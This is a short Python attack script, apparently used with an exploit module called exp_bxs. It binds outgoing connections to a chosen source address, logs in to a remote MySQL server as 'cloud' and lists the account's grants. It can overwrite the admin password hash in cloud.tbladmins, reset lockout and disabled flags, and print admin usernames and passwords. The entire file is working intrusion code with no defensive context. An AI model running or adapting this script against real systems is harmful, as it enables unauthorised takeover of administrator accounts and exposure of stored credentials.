#!/usr/bin/env python3
import sys, socket
argv=sys.argv[:]
sys.argv=['mysql_cloud','127.0.0.1','3306']
sys.path.insert(0,'/rogue')
import exp_bxs
SRC='192.168.100.100'; DST='192.168.100.101'; PORT=3306
PASS=argv[1]
HASH=argv[2] if len(argv)>2 else None
def create(addr, timeout=15, *a, **k):
    s=socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((SRC,0))
    s.settimeout(timeout)
    s.connect((addr[0], addr[1]))
    return s
exp_bxs.socket.create_connection=create
c=exp_bxs.Conn(DST,PORT,'cloud',PASS,timeout=30)
print("connected as", c.query("SELECT CURRENT_USER()"))
print("grants:", c.query("SHOW GRANTS"))
if HASH:
    c.query("UPDATE cloud.tbladmins SET password='%s', passwordhash='%s', loginattempts=0, disabled=0 WHERE id=1"%(HASH,HASH))
    print("updated admin password + passwordhash")
print("admin row:", c.query("SELECT id,username,password FROM cloud.tbladmins"))
c.close()
